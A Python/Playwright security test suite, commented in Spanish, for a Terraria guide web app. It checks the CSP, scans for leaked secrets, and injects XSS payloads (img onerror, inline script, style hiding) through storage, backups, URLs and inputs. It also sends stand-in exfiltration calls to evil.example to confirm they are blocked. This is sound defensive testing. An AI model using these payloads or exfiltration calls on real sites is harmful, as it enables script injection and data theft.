#!/usr/bin/env python3
"""Prueba de seguridad de la Guía Terraria.

Uso (desde la carpeta del repositorio):
    pip install playwright && python -m playwright install chromium
    python3 pruebas/seguridad.py

Hace dos cosas:
 1. Revisión del código sin abrirlo: secretos (también en el historial de git), política de seguridad (CSP), huellas,
    cosas de otras webs, funciones peligrosas, claves de almacenamiento, imágenes y archivos sin conexión.
 2. Ataques reales en un Chrome sin ventana, con la app en su dirección de verdad pero servida desde esta carpeta.
    Se intenta colar código por cada entrada (lo guardado, la copia de seguridad, la dirección, las casillas de texto),
    primero sin la CSP y luego con ella, y se comprueba que la app no lee, muestra, cambia ni envía datos de otras apps.
Termina con código 0 si todo va bien y 1 si algo falla. Si falta Playwright, también falla.
"""
import json, re, subprocess, sys, tempfile
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parent))
import huellas
from servidor import ENTORNO, HOST, RAIZ, URL, arranca, argumentos, pedidas

MAL = []


def ok(n, c, d=''):
    print(('  OK   ' if c else '  MAL  ') + n + ('' if c or not d else f'  ->  {str(d)[:400]}'))
    if not c:
        MAL.append(n)


# ---------------------------------------------------------------- 1. revisión del código
def estatica():
    print('1. Revisión del código')
    secretos = re.compile(r'github_pat_[A-Za-z0-9_]{30,}|gh[pousr]_[A-Za-z0-9]{30,}|xox[abp]-[A-Za-z0-9-]{10,}|AKIA[0-9A-Z]{16}'
                          r'|-----BEGIN [A-Z ]*PRIVATE KEY|AIza[0-9A-Za-z_-]{35}|sk-[A-Za-z0-9]{32,}')
    todos = [p for p in RAIZ.rglob('*') if p.is_file() and '.git' not in p.parts and '__pycache__' not in p.parts]
    textos = [p for p in todos if p.suffix not in ('.png', '.woff2')]
    hall = [str(p.relative_to(RAIZ)) for p in textos if secretos.search(p.read_text(errors='ignore'))]
    ok('Sin tokens ni claves en los archivos', not hall, hall)
    if (RAIZ / '.git').exists():
        h = subprocess.run(['git', '-C', str(RAIZ), 'log', '-p', '--all'], capture_output=True, text=True, errors='ignore')
        ok('Sin tokens ni claves en el historial de git', h.returncode == 0 and not secretos.search(h.stdout), h.stderr)
    imgs = sorted(str(p.relative_to(RAIZ)) for p in todos if p.suffix.lower() in ('.png', '.jpg', '.jpeg', '.gif', '.webp', '.svg', '.ico', '.avif'))
    ok('Las únicas imágenes son los iconos propios', all(i.startswith('iconos/') for i in imgs) and len(imgs) == 5, imgs)

    html = (RAIZ / 'index.html').read_text()
    m = re.search(r'<meta http-equiv="Content-Security-Policy" content="([^"]+)"', html)
    csp = {d.split()[0]: d.split()[1:] for d in (m[1] if m else '').split(';') if d.strip()}
    ok('Hay política de seguridad (CSP) y por defecto no deja nada', csp.get('default-src') == ["'none'"])
    for d in ('script-src', 'style-src', 'img-src', 'font-src', 'manifest-src', 'worker-src'):
        ok(f'CSP: {d} solo de la carpeta de la app', csp.get(d) == [URL], csp.get(d))
    for d in ('connect-src', 'object-src', 'frame-src', 'base-uri', 'form-action'):
        ok(f'CSP: {d} cerrado del todo', csp.get(d) == ["'none'"], csp.get(d))
    ok('CSP: ninguna otra regla la abre', set(csp) == {'default-src', 'script-src', 'style-src', 'img-src', 'font-src', 'manifest-src', 'worker-src', 'connect-src', 'object-src', 'frame-src', 'base-uri', 'form-action'}, set(csp))
    ok('La CSP es lo primero de la cabecera y después la protección contra marcos',
       re.search(r'<head><meta charset="utf-8">\s*<meta http-equiv="Content-Security-Policy"[^>]*>\s*<script src="marco.js"', html) is not None)
    ok('No se manda la dirección a otras webs (referrer)', '<meta name="referrer" content="no-referrer">' in html)
    ok('Huellas SHA-256 al día (python3 pruebas/huellas.py)', huellas.actualiza(html) == html)
    et = re.findall(r'<script[^>]*>|<link rel="stylesheet"[^>]*>', html)
    ok('Todos los scripts y estilos son archivos propios con huella', len(et) >= 11 and all(re.search(r'(?:src|href)="[\w-]+\.(?:js|css)" integrity="sha256-', e) for e in et), et)
    ok('Sin atributos on...= ni style= en el HTML', not re.search(r'\s(on[a-z]+|style)\s*=\s*["\']', html, re.I))
    ok('Nada de otras webs en el HTML ni en los estilos', not re.search(r'(?:src|href)="(?:[a-z]+:|//)', html) and not re.search(r'@import|url\(\s*["\']?(?:[a-z]+:|//)', (RAIZ / 'estilos.css').read_text(), re.I))

    js = {p.name: p.read_text() for p in RAIZ.glob('*.js')}
    todo = '\n'.join(js.values())
    for f, s in sorted(js.items()):
        malo = re.findall(r'innerHTML|outerHTML|insertAdjacentHTML|createContextualFragment|DOMParser|\beval\s*\(|\bFunction\s*\(|document\.write|set(?:Timeout|Interval)\(\s*[\'"`]|srcdoc|javascript:|\bimport\s*\(|importScripts', s)
        ok(f'{f}: sin funciones que convierten texto en código o HTML', not malo, malo)
        red = re.findall(r'\bfetch\s*\(|XMLHttpRequest|WebSocket|EventSource|sendBeacon', s)
        ok(f'{f}: no se conecta a ningún sitio', not red or f == 'sw.js', red)
        urls = {re.match(r'https?://[^/\'"`\s]+', u)[0] for u in re.findall(r'https?://[^\s\'"`)]+', s)} - {'http://www.w3.org', 'https://terraria.wiki.gg'}
        ok(f'{f}: sin direcciones de terceros', not urls, urls)
    claves = dict(re.findall(r"\b(K\w*)='([^']+)'", todo))
    ok('Todas las claves de almacenamiento son de esta app (terraria_)', claves and all(v.startswith('terraria_') for v in claves.values()), claves)
    usos = {k.strip() for k in re.findall(r'(?:localStorage|sessionStorage)\.(?:getItem|setItem|removeItem)\(\s*([^,)]+)', todo)} | {k.strip() for k in re.findall(r'(?<![\w$.])dato\(\s*([^,)=]+)', todo)}
    ok('Solo usa esas claves', all(u == 'k' or u.split('+')[0] in claves for u in usos), usos)
    ok('No recorre el almacenamiento ni abre bases de datos', not re.search(r'(?:local|session)Storage\s*(?:\.key\(|\.length|\.clear|\[)|\((?:local|session)Storage\)|indexedDB|document\.cookie', todo))
    ok('Los enlaces de fuera llevan rel="noopener noreferrer"', todo.count("target:'_blank'") == todo.count("target:'_blank',rel:'noopener noreferrer'") >= 1 and 'window.open' not in todo)
    ok('No exporta CSV ni Excel (si algún día lo hace, hay que proteger = + - @)', not re.search(r'text/csv|\.csv\b|\.xlsx\b', todo))
    sw = js['sw.js']
    lista = re.findall(r'"([^"]+\.(?:js|css|woff2|png|html|webmanifest))"', sw)
    falta = [str(p.relative_to(RAIZ)) for p in todos if p.suffix in ('.js', '.css', '.woff2', '.html', '.webmanifest') and p.name != 'sw.js' and str(p.relative_to(RAIZ)) not in lista]
    ok('sw.js guarda para usar sin conexión todos los archivos', not falta and all((RAIZ / f).is_file() for f in lista), falta)
    ok('sw.js: versión subida tras el último cambio (python3 pruebas/huellas.py)', huellas.version(sw, html) == sw)
    ok('sw.js: caché propia, y solo borra las suyas', re.search(r'CACHE = "terraria-v\d+"', sw) and re.findall(r'caches\.delete', sw) == ['caches.delete'] and 'k.startsWith("terraria-") && k !== CACHE' in sw)
    ok('sw.js solo sirve archivos de su propio origen', 'origin !== location.origin' in sw)
    y = (RAIZ / '.github/workflows/seguridad.yml').read_text()
    ok('GitHub pasa las dos pruebas en cada cambio, con permiso solo de lectura', all(x in y for x in ('push', 'pull_request', 'workflow_dispatch', 'contents: read', 'fetch-depth: 0', 'pruebas/seguridad.py', 'pruebas/uso.py')) and 'continue-on-error' not in y)


# ---------------------------------------------------------------- 2. ataques en el navegador
P = 'x"\'><pwn data-pwn=1></pwn><img src=x onerror="window.pwned=1"><style>body{display:none}</style><script>window.pwned=3</script>'
TOKEN = 'github_pat_' + 'A' * 82
PASS = 'contrasena-de-vacaciones'
HAB = 'SECRETO-HABITICA-123'
INIT = r'''(()=>{if(window.__lect)return;window.__lect=[];window.__csp=[];for(const f of['getItem','setItem','removeItem']){const g=Storage.prototype[f];
 Storage.prototype[f]=function(k,...a){window.__lect.push(String(k));return g.call(this,k,...a)}};
 document.addEventListener('securitypolicyviolation',e=>window.__csp.push(e.violatedDirective+' '+e.blockedURI))})()'''
MALO = {'v': 1, 'j': {P: 1, 'King Slime': P, '__proto__x': 1}, 'n': {P: P, 'Guide': {P: 1}}, 'h': {P: 1, 'casa': P}, 't': {P: 1, 'Starfury': [P]},
        'g': {'i:Zenith': {P: 1, 'Zenith>' + P: 1, 'Zenith>Starfury': P}, P: {P: 1}}, 'metas': [P, 'i:' + P, 'i:Zenith', {'a': P}, 'i:constructor', 'j:toString'],
        'c': P, 'm': P, 'vida': P, 'pico': P, 'ini': P, P: P}
MALO_TXT = json.dumps(MALO)[:-1] + ',"__proto__":{"pwned":1,"vida":' + json.dumps(P) + '}}'
RECORRE = r'''()=>{const v=[],mira=w=>{if(document.querySelector('pwn,[data-pwn],body script:not([src]),#app style')||window.pwned||getComputedStyle(document.body).display==='none')v.push(w)};
 const hist=history.length;
 for(const[k]of SEC){try{sec=k;pila=[];pinta();pintaFicha()}catch(e){v.push('error '+k+': '+e.message)}mira(k)}
 for(const[t,k]of [...VISIBLES,...DONDE.map(d=>['do',d.i]),['an','x'],['ca','x'],['fe','x'],['ma','x']]){try{pila=[[t,k]];pintaFicha(true)}catch(e){v.push('error '+t+' '+k+': '+e.message)}mira(t+' '+k)}
 sec='ahora';pila=[];pinta();pintaFicha();return v.slice(0,8)}'''


def navegador():
    from playwright.sync_api import sync_playwright
    print('2. Ataques en el navegador')
    srv, puerto = arranca()
    tmp = Path(tempfile.mkdtemp())
    salidas = []
    with sync_playwright() as pw:
        b = pw.chromium.launch(args=argumentos(puerto), env=ENTORNO)

        def contexto(sin_csp=False):
            c = b.new_context(bypass_csp=sin_csp, viewport={'width': 390, 'height': 844}, is_mobile=True, has_touch=True, accept_downloads=True, service_workers='block')
            c.add_init_script(INIT)
            c.on('request', lambda r: salidas.append(r.url))
            return c

        def pagina(c, url=URL + '?nosw', antes=None):
            g = c.new_page(); g.errores = []
            g.on('pageerror', lambda e: g.errores.append(str(e)[:120]))
            if antes:
                g.goto(URL + 'iconos/icono-192.png'); g.evaluate(antes)
            g.goto(url); g.wait_for_timeout(250)
            return g

        def limpio(g, n):
            v = g.evaluate(RECORRE); g.wait_for_timeout(150)
            v += ['código ejecutado'] if g.evaluate('!!window.pwned') else []
            ok(n + ': nada se ejecuta, se pinta como HTML ni rompe la app', not v and not g.errores, v + g.errores)

        # Primero sin CSP (prueba la limpieza de datos por sí sola) y luego con ella
        for sc in (True, False):
            et = ' (sin CSP)' if sc else ''
            c = contexto(sc)
            g = pagina(c, antes=f"localStorage.setItem('terraria_v1',{json.dumps(MALO_TXT)});localStorage.setItem('terraria_tema',{json.dumps(P)});localStorage.setItem('terraria_seccion',{json.dumps(P)});localStorage.setItem('terraria_noinst',{json.dumps(P)})")
            limpio(g, f'A{et}. Progreso guardado manipulado')
            ok(f'A{et}. Al abrir se queda solo con lo conocido', '<' not in g.evaluate('JSON.stringify(S)') and g.evaluate("S.metas.join()==='i:Zenith'&&S.vida===100&&S.c===''&&!({}).pwned"), g.evaluate('JSON.stringify(S)'))
            g.evaluate("cambia(()=>marca('j','Golem',1),'')")
            ok(f'A{et}. Lo que se vuelve a guardar está limpio', '<' not in g.evaluate("localStorage.getItem('terraria_v1')"))
            c.close()
            for roto in ('{', 'null', '[]', '"x"', '{"v":9}', '{"v":1,"j":5,"metas":{"length":9e9}}'):
                c = contexto(sc); g = pagina(c, antes=f"localStorage.setItem('terraria_v1',{json.dumps(roto)})")
                ok(f'A{et}. Progreso ilegible {roto[:16]}: la app abre igual', g.locator('#vista .card').count() > 1 and not g.errores, g.errores)
                c.close()

            c = contexto(sc); g = pagina(c)
            f = tmp / 'copia.json'; f.write_text('{"app":"terraria-guia","v":1,"' + P.replace('\\', '').replace('"', '\\"') + '":1,"estado":' + MALO_TXT + '}')
            g.set_input_files('#copia', str(f)); g.wait_for_selector('#pregunta .b'); g.click('#pregunta >> text=Recuperar copia'); g.wait_for_timeout(200)
            limpio(g, f'B{et}. Copia de seguridad manipulada')
            ok(f'B{et}. Lo guardado tras recuperarla está limpio', '<' not in g.evaluate("localStorage.getItem('terraria_v1')") and g.evaluate("S.metas.length===1"))
            f2 = tmp / 'grande.json'; f2.write_bytes(b' ' * 3_000_000); g.set_input_files('#copia', str(f2)); g.wait_for_timeout(150)
            ok(f'B{et}. Rechaza copias enormes', 'grande' in g.inner_text('#av'))
            c.close()

            c = contexto(sc)
            q = P.replace('%', '%25').replace('#', '%23').replace('&', '%26')
            g = pagina(c, URL + '?nosw&abrir=' + q + '#' + P)
            ok(f'C{et}. Dirección manipulada: abre en Ahora', g.evaluate("sec==='ahora'&&!pila.length&&!document.querySelector('pwn,[data-pwn]')&&!window.pwned") and not g.errores, g.errores)
            g.evaluate("p=>{history.replaceState({s:'jefes',p:[['ob',p],[p,p],['je','constructor'],['ob','__proto__'],p,null]},'')}", P); g.reload(); g.wait_for_timeout(200)
            ok(f'C{et}. Historial manipulado: se ignora lo desconocido', g.evaluate("sec==='jefes'&&!pila.length&&!document.querySelector('pwn,[data-pwn]')&&!window.pwned") and not g.errores, [g.evaluate('JSON.stringify(pila)'), g.errores])
            c.close()

            c = contexto(sc); g = pagina(c)
            for s, sel in (('objetos', '#oq'), ('partida', '#mq')):
                g.evaluate(f"va('{s}')"); g.fill(sel, P); g.wait_for_timeout(100)
                ok(f'D{et}. Texto peligroso en la casilla de {s}', g.evaluate("!document.querySelector('pwn,[data-pwn]')&&!window.pwned&&!document.querySelector('#vista img')") and not g.errores, g.errores)
            limpio(g, f'D{et}. Después de escribir texto peligroso')
            r = g.evaluate('''p=>{const c=$('#vista');vacia(c,h('p',p),h('p',{title:p,'data-v':p},[p]),nombre(p),h('p',rico('Texto '+p+' {Zenith}')),lista([p]),h('a',{href:'javascript:window.pwned=5',onclick:'window.pwned=6'},p));aviso(p,p,()=>{});
                return[c.querySelectorAll('p')[0].textContent===p,$('#av').textContent.includes(p),!c.querySelector('a').hasAttribute('href')&&!c.querySelector('a').hasAttribute('onclick'),!document.querySelector('pwn,[data-pwn],#vista img,#av img')]}''', P)
            g.wait_for_timeout(200)
            ok(f'D{et}. Todo lo que pinta la app sale como texto, aunque lleve código', all(r) and not g.evaluate('!!window.pwned'), r)
            c.close()

        # E. datos de otras apps del dominio
        vac = json.dumps({'token': TOKEN, 'pass': PASS})
        otras = f"localStorage.setItem('habitos_v1_hab',{json.dumps(HAB)});localStorage.setItem('vacaciones_v1_sync',{json.dumps(vac)});document.cookie='otra={HAB};path=/;secure'"
        c = contexto(); g = pagina(c, antes=otras)
        g.click('text=Acabo de empezar'); g.evaluate(RECORRE); g.evaluate("va('ajustes')")
        with g.expect_download() as d:
            g.click('text=Guardar copia')
        exp = Path(d.value.path()).read_text()
        g.click('text=Empezar de cero >> nth=-1'); g.click('#pregunta >> text=Empezar de cero >> nth=-1'); g.wait_for_timeout(200)
        aj = sorted({k for k in g.evaluate('__lect') if not k.startswith('terraria_')})
        ok('E. No lee ni toca claves de otras apps', not aj and len(g.evaluate('__lect')) > 3, aj)
        ve = g.content() + exp + ' '.join(salidas) + ' '.join(x[1] for x in pedidas)
        ok('E. No muestra, exporta ni envía datos de otras apps', not any(x in ve for x in (HAB, TOKEN, PASS)))
        ok('E. No cambia los datos de otras apps, ni al empezar de cero', g.evaluate("localStorage.getItem('habitos_v1_hab')") == HAB and g.evaluate("localStorage.getItem('vacaciones_v1_sync')") == vac)
        c.close()

        # F. la política de seguridad bloquea código metido a la fuerza y envíos
        antes = len(salidas)
        c = contexto(); g = pagina(c)
        g.evaluate("""()=>{document.body.insertAdjacentHTML('beforeend','<img src=x onerror="window.pwned=1"><style>body{display:none}</style><iframe src="https://evil.example/m"></iframe>');
            for(const u of['https://carlosmera10.github.io/habitos/app.js','https://evil.example/a.js']){const s=document.createElement('script');s.src=u;document.head.append(s)}
            const t=document.createElement('script');t.textContent='window.pwned=2';document.head.append(t);
            const i=new Image;i.src='https://evil.example/robo?d=1';navigator.sendBeacon('https://evil.example/b','x');
            fetch('https://evil.example/x').catch(()=>{});fetch('https://carlosmera10.github.io/habitos/').catch(()=>{})}""")
        g.wait_for_timeout(400); v = g.evaluate('__csp')
        ok('F. Bloquea código escrito dentro de la página', not g.evaluate('window.pwned') and any('script-src' in x and 'inline' in x for x in v), v)
        ok('F. Bloquea scripts de otras webs y de otras apps del dominio', any('habitos/app.js' in x for x in v) and any('a.js' in x for x in v), v)
        ok('F. Bloquea estilos y marcos colados', g.evaluate("getComputedStyle(document.body).display") != 'none' and any('frame-src' in x for x in v), v)
        ok('F. Bloquea cualquier envío de datos', any('img-src' in x and 'robo' in x for x in v) and sum('connect-src' in x for x in v) >= 3, v)
        c.close()
        ok('F. Ninguna de esas conexiones ha llegado a salir', not [x for x in pedidas if x[0].split(':')[0] != HOST or not x[1].startswith('/terraria/')], pedidas[-5:])

        # G. dentro de un marco de otra web no se muestra
        c = contexto(); g = c.new_page(); g.goto('https://evil.example/'); g.wait_for_timeout(700)
        fr = next((x for x in g.frames[1:] if x.url.startswith(URL)), None)
        oculta = fr is not None and fr.evaluate("getComputedStyle(document.documentElement).display") == 'none' and fr.evaluate("!document.querySelector('#vista')?.children.length")
        ok('G. No se muestra dentro de un marco de otra web', oculta or g.url.startswith(URL), g.url)
        c.close()
        fuera = {x[0] for x in pedidas} - {HOST, 'evil.example'}
        ok('Ninguna conexión a otros sitios en toda la prueba', not fuera, fuera)
        b.close()
    srv.shutdown()


if __name__ == '__main__':
    estatica()
    try:
        import playwright  # noqa
    except ImportError:
        ok('Falta Playwright: no se han podido hacer los ataques', False)
    else:
        navegador()
    print('\nResultado:', 'TODO BIEN' if not MAL else f'{len(MAL)} FALLOS: ' + '; '.join(MAL))
    sys.exit(1 if MAL else 0)
